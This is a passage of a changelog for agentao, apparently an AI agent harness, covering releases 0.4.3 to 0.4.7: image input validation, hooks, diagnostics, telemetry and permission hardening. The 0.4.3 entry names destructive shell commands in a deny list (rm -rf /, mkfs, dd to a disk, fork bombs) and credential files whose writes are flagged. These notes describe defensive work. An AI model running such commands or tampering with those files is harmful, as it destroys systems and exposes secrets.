  `promptCapabilities.image: true`, and the host ACP schema gains
  `AcpImageContentBlock` (snapshot `docs/schema/host.acp.v1.json` bumped).
  The untrusted payload is validated at the boundary: `mimeType` must be
  `image/*`, `data` must be valid base64 within a 20 MB per-image cap, and
  a prompt may carry at most 16 images — each violation is a clean
  `-32602 INVALID_PARAMS`. The CLI `/image` command enforces the same
  size/count caps, and `/clear` · `/new` now drop any staged images so
  they cannot leak into the next session. `/image` re-validates the bytes
  it actually read (not just the earlier `stat()`), closing a TOCTOU gap
  where a file truncated or grown between the size check and the read could
  stage an empty or oversized block. The image wire carries only inline
  `{data, mimeType}`: any other key (`uri`, `path`, `apiKey`, `baseUrl`,
  `_meta`, …) is rejected both at the schema layer (`extra="forbid"`) and in
  the runtime `_parse_prompt` parser (which works on raw dicts and so needs
  its own allowlist), so the handler can never be coaxed into dereferencing a
  host path or smuggling a secret.
  Saving a session whose first user message is image+text now derives its
  title from the text part instead of persisting an empty title.
- **Structured `ask_user`.** The `ask_user` tool now accepts optional
  `header` / `options` / `multiple` / `allow_custom` hints alongside the
  free-form `question`, so the model can offer a choice list while still
  letting the user type a custom answer. The hints flow through the
  `Transport.ask_user` contract to every transport: the CLI renders a
  numbered menu and accepts a number, comma-separated numbers (when
  `multiple`), or custom text — re-prompting when `allow_custom` is false
  and the entry isn't one of the options; the ACP transport forwards them on
  `_agentao.cn/ask_user` (host-agnostic plain-string options, not
  option-cards) and the host ACP schema's `AcpAskUserParams` gains the
  matching fields (snapshot `docs/schema/host.acp.v1.json` bumped); the
  replay recorder captures them. The reply stays a single string (a client
  joins `multiple` selections itself). Backward-compatible: a plain
  `ask_user(question)` keeps its original wire/recording shape, and legacy
  1-arg `Callable[[str], str]` callbacks (the deprecated `ask_user_callback`
  constructor arg, or an `SdkTransport(ask_user=...)` callback) keep working
  — the structured kwargs are forwarded only to callbacks whose signature
  accepts them, dropped otherwise.

## [0.4.7] — 2026-05-17

### Added

- **`agentao doctor` and `agentao config validate` — diagnostics CLI** (#45).
  Two new non-interactive subcommands that aggregate or validate the
  harness's existing signals without instantiating an agent. `doctor`
  covers the `.env` provider check (API-key *presence*, never the value),
  `settings.json`, permissions, MCP, replay, ACP schema export, project +
  user memory stores, plugin diagnostics, and optional-dep probes.
  `config validate` is the narrower companion that only checks
  user-editable config (no plugin section). Output contract is
  `{"ok": bool, "sections": {...}, "findings": [...]}`; errors exit `1`,
  warnings keep exit `0`. `--json` is the contract surface for CI/hosts,
  human-readable is the default. Both are **read-only** (probing an
  absent `memory.db` reports `"absent"` instead of bootstrapping it) and
  reject unknown flags with exit `2`. Implementation in
  `agentao/cli/diagnostics_cli.py`; documented under
  `developer-guide/{en,zh}/cli/12-non-interactive.md`; design rationale in
  `docs/design/codex-reverse-review.md` (2026-05-17 follow-up).

- **`collect_full_plugin_diagnostics()` helper** (#45) in
  `agentao/embedding/plugins/diagnostics.py`. Shared by
  `agentao plugin list` and `agentao doctor` so the two commands cannot
  drift on which plugins they consider failed (it runs the post-load
  `resolve_plugin_entries` / `resolve_plugin_agents` simulation in
  addition to `PluginManager.load_plugins`).

- **`PreToolUse` plugin hooks are now decision-capable** (#39). A hook
  returning `hookSpecificOutput.permissionDecision: "deny"` cancels the tool
  call; `"ask"` flips the plan to the existing confirmation path; `"allow"`
  is a no-op. First `deny` wins, then first `ask`; hook decisions cannot
  override an engine `deny`/`ask`. The dispatch was moved to Phase 1.5 of
  `ToolRunner` so the new `PermissionDecisionEvent` precedes any tool
  `started` event (the ordering contract holds without an after-the-fact
  `cancelled`). A `PLUGIN_HOOK_FIRED` replay event with
  `hook_name: "PreToolUse"` is emitted for parity with the other hook sites.
  MVP supports only the JSON `hookSpecificOutput.permissionDecision` shape;
  exit-code-2 "block" parity, `additionalContext` injection into the model
  prompt, and `updatedInput` rewriting stay out of scope. Full design in
  `docs/design/codex-reverse-review.md`; tests in
  `tests/test_hooks_pre_tool_use_decision.py`.

- **Model latency / TTFT / per-turn tool count telemetry** (#41). Optional
  fields on existing transport/replay events — *no new event types, no
  public host-schema bump*:
  - `LLM_CALL_COMPLETED` now carries `model_latency_ms` (a stable
    intent-named alias of the existing `duration_ms`) and `first_token_ms`
    (TTFT — the monotonic timestamp of the first streamed text chunk
    minus call start; `None` for tool-only responses or failures before
    the first delta). Both the ok and error emit paths include them.
  - `TURN_END` carries `tool_count` (the per-turn count bumped after each
    tool batch in the chat loop); the replay adapter mirrors it onto the
    `TURN_COMPLETED` replay record.
  - Compaction duration was already covered: `CONTEXT_COMPRESSED` has long
    carried `duration_ms` and is now documented as the stable
    compaction-duration field.
  Hosts subscribe via the transport event stream (same path cost/usage
  tracking already uses). Not re-exposed on `agentao.host` Pydantic models
  yet — the host contract does not currently project LLM-call events, and
  adding that surface is a larger decision than this increment.

- **`/compact` manual-compaction command** (#38, #40). Runs full history
  compaction (`compress_messages(is_auto=False)`) on demand, without waiting
  for the auto-compaction threshold. Handler in
  `agentao/cli/commands/compact.py`; documented in `CLAUDE.md` and in
  `developer-guide/{en,zh}/cli/7-context-status.md`.

### Fixed

- **Empty final assistant content is no longer pushed into history** (#42).
  The chat loop used to append an empty assistant message when the model
  produced only a tool call and no text on the final iteration, leaving a
  malformed history entry that some providers reject on the next turn.

### Changed

- **`web_fetch` no longer silently falls back to crawl4ai.** The previous
  behavior auto-routed JS-rendered or failing fetches through a local
  headless browser whenever `crawl4ai` was installed — meaning a `[full]`
  install changed runtime behavior just by being present. The new model is
  opt-in via the `AGENTAO_WEB_FETCH_FALLBACK` env var:
  - `none` (default) — direct httpx fetch only; on a JS-detected page the
    static shell is returned with a `Note:` line telling the LLM the content
    is likely incomplete.
  - `jina` — falls back to [Jina Reader](https://r.jina.ai); the URL is sent
    to a third-party service, disclosed in the tool description and in a
    `Fallback: jina reader (https://r.jina.ai/<url>)` line on the result so
    the audit surface matches the actual outbound request.
  - `crawl4ai` — falls back to the local headless browser (requires
    `pip install agentao[crawl4ai]` and `playwright install chromium`).
  Rationale: the confirmation prompt and host-visible URL must match the
  actual outbound destination — silently proxying user-supplied URLs through
  a third party breaks the audit contract embedded hosts depend on.

### Added

- **`AGENTAO_WEB_FETCH_FALLBACK`** env var (values: `none` | `jina` |
  `crawl4ai`). Read once at `WebFetchTool` construction; invalid values log
  a warning and degrade to `none`.
- **`JINA_API_KEY`** env var (optional). When set, the Jina Reader fallback
  sends `Authorization: Bearer <key>` for higher rate limits.

### Internal

- `crawl4ai` import moved from module top to inside `_fetch_with_crawl4ai()`
  so `[full]` users no longer pay the Playwright/Chromium import cost on
  `web.py` import.

## [0.4.6] — 2026-05-08

A non-interactive automation release on top of 0.4.5. The new
`agentao run` subcommand is the headline; `agentao -p` is
reimplemented as a thin shim so both surfaces share one structured
result envelope and one exit-code table. **No public Python API or
wire-format change**, but `-p` callers that script on exit codes
must read the migration note below — `max_iterations` moved from
exit `2` to exit `4`, and exit `2` now means "invalid usage / spec
validation failed". Everything else upgrades in place via
`pip install -U agentao`.

### Added

- **`agentao run` subcommand (M0).** Structured automation surface:
  YAML/JSON spec on stdin or `--spec FILE`, merged with explicit
  CLI overrides, executed as one Agentao turn, emitting either the
  final assistant text (`--format text`) or one machine-readable
  envelope (`--format json`). The spec contract (`RunSpec` /
  `RunPermissionRule(s)` / `RunOutputOptions`) and the result
  envelope (`RunResult` / `RunErrorEnvelope` / `RunUsage`) are
  Pydantic models with `extra="forbid"`, so unknown spec fields
  fail loudly (exit `2`). `--spec` and piped stdin are mutually
  exclusive. Secrets (`api_key`) are never accepted in the spec —
  they stay in the environment or in a host-injected client.
  Inline `--prompt` is supported for ad-hoc callers who want
  structured output without a YAML file. Full M0 design captured in
  `docs/implementation/NON_INTERACTIVE_RUN_PLAN.{md,zh.md}` and
  documented for users in
  `developer-guide/{en,zh}/cli/12-non-interactive.md`.

- **Unified exit-code table for `agentao run` and `agentao -p`.**
  Both surfaces now exit `0` on success, `1` on runtime error, `2`
  on invalid usage / spec validation failure / unknown spec field,
  `3` on permission / interaction required (no interactive
  approval), `4` on max iterations, and `130` on SIGINT / SIGTERM.
  Implemented in `agentao/cli/run.py:_classify_outcome`.

- **Non-interactive transport (`agentao.transport.non_interactive`).**
  Records permission rejections, max-iteration hits, and
  interaction-required prompts as `RunErrorEnvelope` shapes the run
  pipeline can read off without touching `Agentao` internals.
  Composes `EventBroadcaster`, so the run pipeline can subscribe to
  `TOOL_COMPLETE` for the `tool_calls` counter.

- **`Agentao.add_event_observer` / `Agentao.remove_event_observer`.**
  Sync pass-throughs to `EventStream.add_observer` for consumers
  (notably the `agentao run` pipeline) that cannot drive the async
  `events()` iterator. The callback fires inline on the producer
  thread; `EventStream` swallows raised exceptions.

- **`EventStream._has_listeners()`.** Returns `True` when an async
  subscriber **or** a sync observer is attached. The narrower
  `_has_subscribers()` is kept for callers that care specifically
  about async-subscriber state.

- **§7.7 Multi-Agent Kanban Scheduling blueprint.** New cookbook
  chapter in Part 7 of the developer guide that anchors on the
  external derivative project
  [`jin-bo/agentao-kanban`](https://github.com/jin-bo/agentao-kanban).
  This is the first Part 7 blueprint that addresses the
  "many specialized agents as a system" shape rather than
  "embed one Agentao instance into a product"; it fills the gap
  that 7.1–7.6 leave open.

- **Plugin runtime/loader import-boundary contract test
  (`tests/test_plugin_boundary_contract.py`).** Imports
  `agentao.plugins` in a fresh subprocess and asserts that none of
  `agentao.embedding.plugins.{manager, manifest, diagnostics, mcp,
  resolvers}.*` and no YAML parser is pulled in transitively. Turns
  the runtime/loader split that landed in 5a/5b into an executable
  invariant rather than a convention. Documented under "Import map
  after 5a/5b" in `docs/design/core-boundary-review.{md,zh.md}`.

### Changed

- **`agentao -p` is now a thin shim** over
  `agentao run --format text --prompt …` (`run_print_mode` in
  `agentao/cli/entrypoints.py`). The success path
  (`prompt → final_text → exit 0`) and runtime-error path
  (exit `1`) are unchanged. The behavior delta is the exit code
  mapping listed above and the appearance of exit `3` for
  permission / interaction requirements that previously never
  surfaced from `-p` (it had no permission rejection path). Tests
  covering the delta are in `tests/test_run_subcommand.py`.

- **Spec-side permission rules layered on top of user rules.**
  `PermissionEngine` now accepts spec-injected `allow` / `deny`
  rules from `agentao run`'s spec without disturbing the existing
  project + user precedence. Action injection is isolated in
  `RunPermissionRule.to_engine_dict` so `extra="forbid"` can flatly
  reject hand-written `action:` fields in YAML.

- **Logger / `agentao.log` silencing knobs documented across the
  embedding entrypoints.** New canonical anchor at `docs/guides/embedding.md
  §2 → "Optional: silencing or redirecting agentao.log"` with a knob
  matrix and `Agentao(...)` / `LLMClient(...)` recipes; the rest of
  the doc set
  (`docs/guides/logging.md`, `developer-guide/{en,zh}/part-2/2-constructor-reference.md`,
  `developer-guide/{en,zh}/part-6/6-observability.md`) crosslinks
  to it. Pure documentation; the
  `LLMClient.__init__` short-circuit on `logger=` and the
  `log_file=None` knob both already exist.

### Deferred

Carried over from 0.4.5 unless noted:

- `--format jsonl` live event stream + a new `RunLifecycleEvent`
  type. Tracked in `NON_INTERACTIVE_RUN_PLAN.md` Post-MVP.
- Spec `attachments:` / `provider:` (multi-provider env-var prefix
  selection) / per-run `plugins:` fields. Same tracker.
- SIGINT-precise JSONL termination (M0 ships best-effort signal
  routing through `CancellationToken`).
- Session resume from `agentao run`.
- A checked-in JSON Schema snapshot for `RunSpec` / `RunResult`.
- `agentao.harness` deprecated alias removal — still scheduled for
  0.5.0.
- The eight legacy `Agentao(...)` callback kwargs — signature
  surgery scheduled for 0.5.0; they continue to emit a single
  `DeprecationWarning` per construction.
- `agentao/session.py` shim removal + `Path.cwd()` fallback removal
  — scheduled for 0.5.0.
- `PermissionEngine` legacy auto-load path tightening into a hard
  error.
- `bashlex`-based supersedence of the workspace-write
  sensitive-write preset's regex tier. Carried over from 0.4.3.
- PreCompact gate, `http`-type Stop hooks, plugin-hook events in
  the host public model, hook attachment pipeline. All carried
  over from 0.4.4.
- `docs/releases/v0.4.0.md` and `v0.4.1.md` backfill.

### Migration

- **`-p` callers that script on exit codes:** the only mapping that
  changed is `max_iterations`; if your CI checks
  `[ $? -eq 2 ]` to detect "answer may be incomplete", change it to
  `[ $? -eq 4 ]`. Treat `2` as "invalid usage / spec error" going
  forward. New exits `3` (permission / interaction) and `130`
  (SIGINT) are additive — they never appeared from `-p` before.
- **Hosts that build `PermissionEngine` from a spec-shaped object**
  can now pass `RunPermissionRule.to_engine_dict("allow"|"deny")`
  to get an engine-ready dict, or use the existing
  `PermissionEngine(rules=...)` ctor kwarg directly.
- **Hosts that don't want `agentao` to mutate their root logger**
  should pass `logger=` to `Agentao(...)` (or to `LLMClient` if
  building it directly). That single switch also silences the
  default `<wd>/agentao.log` file. See `docs/guides/embedding.md §2`.
## [0.4.5] — 2026-05-07

A core-boundary review release. Architectural cleanup of the embedded-host
boundary — replay state externalized from `Agentao`, persistent-session
module relocated, `PermissionEngine` file I/O extracted, plugin loader
relocated, and the legacy `Agentao(...)` callback surface formally
deprecated. **No breaking changes; no public API or wire-format change.**
`pip install -U agentao` upgrades in place from any 0.4.x release.

### Added

- **`Transport.subscribe(listener)`** — optional fan-out method on the
  `Transport` Protocol. Returns an idempotent unsubscribe callable;
  notify uses snapshot iteration so subscribing or unsubscribing
  mid-emit is safe; listener exceptions are swallowed and never poison
  the runtime emit path. `NullTransport` and `SdkTransport` provide it
  by composing `agentao.transport.EventBroadcaster` (also re-exported
  from `agentao.transport`) so from-scratch transports (ACP, message
  queues) can opt in the same way. Probe with
  `getattr(transport, "subscribe", None)` since bespoke implementations
  may omit it.

- **`TURN_BEGIN` / `TURN_END` event types** — fire **once per
  user-driven turn**, distinct from `TURN_START` (which fires once per
  LLM iteration inside the turn). `TURN_BEGIN` carries the user
  message; `TURN_END` carries final assistant text + `status` (`ok` /
  `error` / `cancelled`) + `error`. Replay recorders subscribe to these
  via `Transport.subscribe()` instead of being reached through agent
  state, removing the runtime-to-replay-adapter direct call path.

- **`agentao.embedding.permission_loader`** — new module hosting the
  on-disk loading of `permissions.json` (project + user scope, JSON
  parsing, env-var expansion). The `PermissionEngine` constructor now
  accepts `rules=` / `loaded_sources=` kwargs to skip disk reads
  entirely — relevant for embedded hosts that build rule sets
  programmatically. The legacy auto-load constructor path
  (`PermissionEngine(project_root=...)` without explicit `rules=`) is
  preserved via lazy delegation to the loader and is **not** deprecated
  in this release.

- **`agentao.embedding.sessions`** — new module hosting
  `save_session` / `load_session` / `list_sessions` /
  `delete_session` / `delete_all_sessions` and their helpers.
  `agentao/session.py` becomes a deprecation shim that wraps the new
  module with the old permissive signature
  (`project_root: Optional[Path] = None`, falling back to
  `Path.cwd()`); the new module's API will require `project_root`
  explicitly once the shim is removed in 0.5.0.

- **`agentao.embedding.plugins/*`** — plugin loader (`manager`,
  `manifest`, `diagnostics`, `mcp`, `resolvers/{skills,agents}`)
  relocated from `agentao/plugins/` to `agentao/embedding/plugins/`.
  `agentao/plugins/` is now runtime-only (validators + LLM-facing
  surfaces); the boundary between "what core needs at runtime" and
  "what the embedding layer needs to discover from disk" matches the
  rest of `agentao.embedding`.

- **`agentao.acp.schema_export`** — host-facing
  `export_host_acp_json_schema()` now lazy-delegates here so
  `agentao.host.schema` no longer eagerly imports `agentao.acp` at
  import time. Function signature, return type, and the snapshot at
  `docs/schema/host.acp.v1.json` are unchanged.

### Changed

- **Replay state externalized into `ReplayManager`.** The `Agentao`
  facade's replay surface (`replay_config` constructor kwarg + 4
  instance attributes + 6 facade methods + `close()` teardown leg) is
  consolidated behind `agentao.replay.manager.ReplayManager`. The
  recorder is now wired by `agentao.embedding.factory` as a
  `Transport.subscribe()` listener, so `chat_loop` no longer reaches
  into `agent._emit_*(...)` and `runtime/turn.py` /
  `runtime/llm_call.py` no longer read agent attributes directly. Six
  deprecated facade methods (`replay_*` etc.) and the
  `replay_config=` kwarg remain as back-compat shims; **scheduled
  removal in 0.5.0**. Touched: `agentao/agent.py`,
  `agentao/transport/{base,broadcast,events,null,sdk}.py`,
  `agentao/replay/{adapter,lifecycle,manager}.py`,
  `agentao/runtime/{turn,llm_call}.py`, `agentao/embedding/factory.py`,
  `agentao/acp/transport.py`.

- **Eight `Agentao(...)` legacy callback kwargs now emit a single
  `DeprecationWarning` per construction.** `confirmation_callback`,
  `step_callback`, `thinking_callback`, `ask_user_callback`,
  `output_callback`, `tool_complete_callback`, `llm_text_callback`,
  `on_max_iterations_callback` — passing any of them surfaces one
  warning that names all eight and points at
  `agentao.embedding.compat.build_compat_transport` as the documented
  migration path. Mixing `transport=` with legacy callbacks (which
  silently ignored the callbacks) now also emits a warning so the
  dead kwargs surface in test runs. Hosts that already pass
  `transport=SdkTransport(...)` or build a compat transport directly
  bypass the warning entirely. The kwargs themselves remain accepted;
  **scheduled removal in 0.5.0**.

- **Plugin validators split from resolvers.** `agentao/plugins/skills.py`
  and `agentao/plugins/agents.py` are now validators-only (runtime
  shape checks, LLM-facing surfaces); resolution (front-matter parsing,
  manifest reading, file discovery) moved to
  `agentao/plugins/resolvers/{skills,agents}.py`. Prerequisite for the
  loader relocation under `agentao/embedding/plugins/`.

- **Persistent-session module path migration.** Production import sites
  in `cli/{commands,session,replay_commands}.py` and
  `acp/session_load.py` now import from `agentao.embedding.sessions`
  and pass `project_root` explicitly. The legacy import path
  (`agentao.session.*`) keeps working through the wrapper shim;
  external test files migrate at 0.5.0 alongside the shim removal.

### Documentation

- **Developer guide — full CLI section ported.** New `cli/` subtree
  (12 chapters in `developer-guide/{en,zh}/cli/`) covering install,
  config, slash commands, sessions, replay, plugins, and the embedding
  cross-references. `developer-guide/index.md` hoisted to top; README
  slimmed to ~210 lines.

- **Developer guide §5.7 Plugin Hooks** — rule-author guide for the
  plugin-hook system (`UserPromptSubmit` / `SessionStart` /
  `SessionEnd` / `PreToolUse` / `PostToolUse` / `PostToolUseFailure` /
  `Stop` / `PreCompact`).

- **Developer guide §4.1 Transport Protocol** (en + zh) — full
  `Transport.subscribe()` section with semantics, probe-before-call
  recipe, and an `EventBroadcaster` composition example for from-scratch
  transports.

- **Developer guide §4.2 AgentEvent Reference** (en + zh) — event-group
  tree updated to wrap `TURN_START` inside the new `TURN_BEGIN` /
  `TURN_END` outer pair; per-event detail blocks added for the two new
  types with the per-turn-vs-per-iteration semantics call-out.

- **Developer guide §2.2 Constructor Reference** (en + zh) and
  **Appendix A API Reference** (en + zh) — legacy-callback collapsible
  relabeled "removed in 0.5.0"; new version-note entries for the
  0.4.x `DeprecationWarning` emission and the 0.5.0 planned
  signature surgery; `build_compat_transport` doc expanded to mark
  `agentao.embedding.compat` as the documented migration surface.

- **`docs/design/core-boundary-review.{md,zh.md}`** — full audit
  doc with verified reverse-import maps, codex baseline comparison,
  per-PR commit-hash backfills, and the priority-table execution log.
  This release ships PRs #1–#5b plus the #6 acp/ wheel-split boundary
  prep; #7 (`agentao.harness/` alias removal) remains scheduled for
  0.5.0.

### 0.5.0 runway (no action required for 0.4.x users)

The following surgeries are scheduled for **0.5.0** and deliberately
**not** shipped here:

- **Eight legacy callback kwargs** removed from the `Agentao(...)`
  signature. Migrate via `transport=SdkTransport(...)` or
  `agentao.embedding.compat.build_compat_transport(...)`.
- **`agentao/session.py` shim** removed; callers migrate to
  `agentao.embedding.sessions` with explicit `project_root=`. The
  shim's `Path.cwd()` fallback is removed at the same time.
- **`agentao.harness` alias** removed (carried over from 0.4.x —
  use `agentao.host` instead). One `DeprecationWarning` emitted on
  first import in 0.4.x.
- **Six `Agentao.replay_*` facade methods** plus the
  `replay_config=` constructor kwarg removed; embedded hosts that need
  the recorder wire it through `agentao.embedding.factory` (already
  the default since 0.4.5).

## [0.4.4] — 2026-05-06

A Claude-Code compatibility + tool-hardening release. **No breaking
changes; no public API or wire-format change.** `pip install -U agentao`
upgrades in place from any 0.4.x release.

### Added

- **`Stop` and `PreCompact` lifecycle hooks** — two new plugin-hook
  events alongside the six existing lifecycle events
  (`UserPromptSubmit`, `SessionStart`, `SessionEnd`, `PreToolUse`,
  `PostToolUse`, `PostToolUseFailure`). Wire shape is Claude Code's
  flat snake_case top-level payload — a hook script written against
  Claude Code's documented Stop / PreCompact stdin shape runs
  unchanged. Stop dispatches at three turn-end sites (`final_response`
  / `max_iterations` / `doom_loop`); PreCompact dispatches at four
  compaction sites (`microcompact`, `full` from `compression_threshold`
  or `api_overflow`, `minimal_history`). `select_matching_rules`
  filters `event + is_supported + _matches` and gates the
  `PLUGIN_HOOK_FIRED` emit so zero-match dispatch produces no event.
  Per-event hook-type allowlist (`SUPPORTED_HOOK_TYPES_BY_EVENT`)
  rejects `prompt`-type rules under Stop / PreCompact at parse time.
  Design rationale in
  `docs/implementation/STOP_PRECOMPACT_HOOKS_PLAN.{md,zh.md}`.

- **Stop control-aware gate** — Stop hooks honor Claude Code's full
  Stop output schema: exit code 2 (block + stderr-as-reason), JSON
  `decision: "block"` + `reason`, plus the documented common output
  fields (`continue`, `stopReason`, `suppressOutput`, `systemMessage`,
  `hookSpecificOutput.additionalContext`). The chat loop is wired at
  three exit sites (natural turn / max-iter / doom-loop) with a
  per-`chat()` re-entry cap to prevent infinite `force_continue`
  loops. `_dispatch_stop` returns a `StopHookResult` and a separate
  `_emit_stop_hook_fired` emits `PLUGIN_HOOK_FIRED` with the
  branch-specific outcome label. Schema additions on the Stop emit:
  `outcome ∈ {"allow", "block", "continue", "continue_at_max_iter",
  "reentry_capped"}`, `turn_end_reason` (discriminator for `continue`
  emits across the three exit sites), `added_context_count`,
  `suppress_output`. PreCompact stays observe-only; PreCompact gate
  is intentionally out of scope (see "Out of scope" below).

- **Edit tool — unicode-fuzzy tier-3 match** — `EditTool` gains a
  third match tier that maps typographic codepoints (smart quotes
  `“ ” ‘ ’`, em-/en-dash `—`/`–`, NBSP, ideographic space, …) to
  ASCII before line-window comparison, mirroring `git apply` fuzzy
  behaviour. Tiers 1 (byte-exact) and 2 (whitespace-flex) hit first;
  the shared `_line_window_matches` / `_apply_match` helpers preserve
  CRLF byte offsets and `replace_all` spans every normalized-equivalent
  occurrence. New `tests/test_edit_unicode_fuzzy.py` covers tier-3
  hits, `replace_all` across mixed dash variants, CRLF preservation,
  and tier-precedence (byte-exact and whitespace-flex must hit before
  tier 3).

### Changed

- **`SearchTextTool` argv hardening** — `_git_grep` now passes the
  pattern via `-e <pattern>` (git grep's `--` is the *pathspec*
  separator, not an option terminator); `_ripgrep` places the pattern
  after `--`. A user-supplied pattern beginning with `-` (`--help`,
  `--pre=...`, a leading `-e` payload) can no longer be parsed as a
  flag by the underlying engine. New
  `tests/test_search_argument_injection.py` covers both engines.

- **`SearchTextTool` rg source-level skip pruning** — `_ripgrep` now
  translates the effective `skip` set into `--glob '!<dir>'` flags so
  heavyweight directories (`node_modules`, `build`, `target`, …) are
  excluded by rg itself rather than post-filtered out of its output.
  Matters most in the non-git fallback path where there is no
  `.gitignore` to lean on. Negative globs are appended *after* the
  positive `file_pattern` glob because rg gives later globs precedence
  — a regression test locks in the ordering. `_effective_skip_dirs`
  opt-in semantics are preserved (a caller who explicitly references
  `node_modules` in their query still searches it).

### Fixed

- **Doom-loop turn finalizer no longer double-dispatches Stop.**
  Previously the `doom_triggered` branch dispatched Stop once and then
  `break`'d into the max-iter finalizer, which dispatched Stop a
  second time with the wrong `turn_end_reason`. The branch now
  finalizes the assistant message and returns directly. Pinned by
  `tests/test_hooks_stop_doom_loop_no_double_dispatch.py`.

- **Hook parser non-string trigger no longer raises.** `_regex_match_full`
  guards non-string trigger / value with an `isinstance` check so a
  malformed config degrades to no-match instead of raising
  `TypeError` from `re.fullmatch`.

### Documentation

- **`docs/implementation/STOP_PRECOMPACT_HOOKS_PLAN.{md,zh.md}`** —
  full two-phase plan with Claude Code compatibility matrix, payload
  shape, dispatcher signatures, replay-event projection, and
  `matched_rule_count` no-emit gate semantics.
- **Developer guide `part-4/2-agent-events.md`** (en + zh) — the
  `PLUGIN_HOOK_FIRED` row now lists `Stop` / `PreCompact` in the
  `hook_name` enumeration with per-name fields and the five-label
  Stop `outcome` matrix.
- **`docs/design/pi-mono-borrow-review.{md,zh.md}`** — reframed as
  Phase A event surface vs Phase B control-aware gate.
- **`docs/design/pi-mono-tools-review.{md,zh.md}`** — new decision
  record covering the Edit tier-3 match and Search argv hardening
  borrow candidates.

## [0.4.3] — 2026-05-04

A permission-hardening + LLM-resilience release. **No breaking changes;
no public API or wire-format change.** `pip install -U agentao` upgrades
in place from any 0.4.x release.

### Added

- **Hardline shell-safety floor** — a new
  `agentao/permissions_hardline.py` denies unrecoverable shell
  operations (`rm -rf /`, `mkfs`, `dd of=/dev/sda`, fork bombs,
  `shutdown`/`reboot`/`halt`, `init 0|6`, `systemctl poweroff|reboot`)
  *before* any rule — including `full-access` — is evaluated. The pattern
  set handles `sudo`/`env` wrappers (with flags and value args), quoted
  paths (`"$HOME"`, `'/etc/passwd'`), split rm flags (`-r -f`,
  `--recursive --force`), path-qualified `rm` (`/bin/rm`), `;`/`&&`/`||`
  + newline separators, and command substitution. Embedded hosts that
  take policy responsibility themselves can opt out via
  `PermissionEngine(enable_hardline=False)`. Decision results now carry
  a stable `reason` taxonomy (`hardline:*`, `mode-preset:*`,
  `user-rule:*`) that hosts can render in audit UIs without parsing
  free-form text. Design rationale in
  `docs/design/permission-hardening-plan.{md,zh.md}`.

- **Workspace-write sensitive-write preset** — a mode-scoped
  preset rule flags shell writes to `~/.bashrc`, `~/.zshrc`, `~/.netrc`,
  `~/.pgpass`, `~/.npmrc`, `~/.pypirc`, and friends via redirection
  (`>`, `>>`, `2>`), `tee`, `cp`/`mv`, or `sed -i`. The rule emits
  **ASK**, not DENY — installers (Homebrew, pyenv, rustup, nvm) and
  devops scripts legitimately edit these files, so the operator gets a
  prompt rather than a wall. `full-access` deliberately doesn't carry
  the rule (literal full access stays literal).

- **MCP `call_tool` error classification** — replaces "retry once on
  any failure" with explicit buckets (`AUTH`, `SESSION_EXPIRED`,
  `TRANSPORT_DROPPED`, `OTHER`). 401/403 surfaces immediately (no
  reconnect storm); session-expired and transport-dropped reconnect
  and retry once; everything else surfaces without reconnecting.
  `connection refused` is intentionally not classified as transport-
  dropped — the server isn't listening at all. The live transport is
  now disconnected before reconnecting so the old subprocess / SSE
  stream doesn't leak for the manager's lifetime. New
  `agentao.mcp.client.classify_mcp_error` + `McpErrorKind` are public.

- **Explicit LLM HTTP retry policy with progress-aware streaming** —
  `LLMClient` now controls retries end-to-end (the OpenAI SDK's built-
  in retry is disabled with `max_retries=0`):

  | Aspect | Behavior |
  |---|---|
  | Retryable | 429 + 5xx + connection errors |
  | Non-retryable | 4xx other than 429 |
  | Backoff | `Retry-After` if present (seconds or HTTP-date), capped at `MAX_BACKOFF_SECONDS`; otherwise jittered exponential |
  | Wall-clock budget | `MAX_TOTAL_RETRY_SECONDS` so a long `Retry-After` cannot strand the caller |
  | Cancellation | Sleeps run through `_interruptible_sleep`; a cancelled token aborts the loop immediately |
  | Streaming | `chat_stream` retries only **before** any chunk has reached `on_text_chunk` — once text is delivered, mid-stream errors propagate so retrying doesn't replay text the user already saw |

  Raised exceptions carry a `.streamed` flag so hosts (and the
  `LLM_CALL_COMPLETED` error event in `runtime/llm_call.py`) can pick
  between regenerate-from-scratch and resume-style retry without
  counting `LLM_TEXT` events themselves. Guards against the historical
  "upstream" substring matching `502` bodies and silently falling back
  to non-streaming, bypassing the retry policy.

- **Tightened config trust boundary** — three escalation paths closed
  (#25):

  1. `PermissionEngine` no longer loads project-scope
     `.agentao/permissions.json`. A checked-in
     `{"tool": "*", "action": "allow"}` would have defeated the user
     policy because the engine returns on the first matching rule. Only
     `<user_root>/permissions.json` is honored; a stray project file is
     logged once and ignored. Permissions are a user/host concern, not
     a cwd concern.
  2. Project `.agentao/mcp.json` is **add-only** — it may declare new
     server names but cannot override a user-scope entry with the same
     key. Collisions warn and skip. Prevents a checked-in `mcp.json`
     from silently redirecting a known name (e.g. `"github"`) to a
     different transport.
  3. `McpTool` surfaces MCP `readOnlyHint` / `destructiveHint`
     annotations as protocol hints — but only when the server is
     trusted, and only to **add** friction (`destructiveHint=true` →
     confirm anyway, regardless of `readOnlyHint`). Per spec, we never
     make tool-use decisions from annotations on untrusted servers.
     New `McpTool.mcp_annotations` property for host introspection.

- **`SearchTextTool` skip-list + ripgrep fallback** — kills the
  "effectively stuck on large trees" failure mode. Default-skips
  `.git`, `node_modules`, `.venv`/`venv`, `__pycache__`, `.tox`,
  `dist`, `build`, `target`, `.next`/`.nuxt`, and the usual language
  caches. Fallback chain becomes `git grep` → `rg` → Python, so
  non-git trees and Windows boxes with `rg.exe` but no `git` are
  rescued. Caller opts back in by naming a skip-dir in `directory` or
  `file_pattern`. Cross-platform via `shutil.which`; no
  `IS_WINDOWS` branching.

- **`/replay delete <id>` and `/replay delete all`** — mirrors
  `/sessions delete`. Removes specific replay files by id-prefix or
  wipes them all (single-key confirmation). The active recorder's file
  is skipped/refused so an in-flight write isn't orphaned.

- **`agentao.redact.mask_secret`** — canonical helper for hiding
  credentials in logs, audit events, and host UIs. Default shape
  `sk-A...3xZk` for long values, `********` (same length) for short
  values, `(not set)` for missing. Forward-looking: no internal
  callers migrated in this release; replaces the next ad-hoc
  truncation site that needs it.

- **Windows UTF-8 console enforcement** — `agentao/__init__.py`
  now calls `_ensure_utf8()` at package import. On Windows, sets
  `PYTHONIOENCODING=utf-8` (only if unset), switches the console
  code page to CP_UTF8 via `kernel32.SetConsoleOutputCP/SetConsoleCP`,
  and reconfigures `sys.stdin`/`stdout`/`stderr` with
  encoding=utf-8 + lenient error handler. POSIX is a single-instruction
  no-op. Embedded hosts that import Agentao from a Windows console
  no longer hit `UnicodeEncodeError` on CJK file paths, curly quotes
  from skill metadata, or model-output emoji.

### Fixed

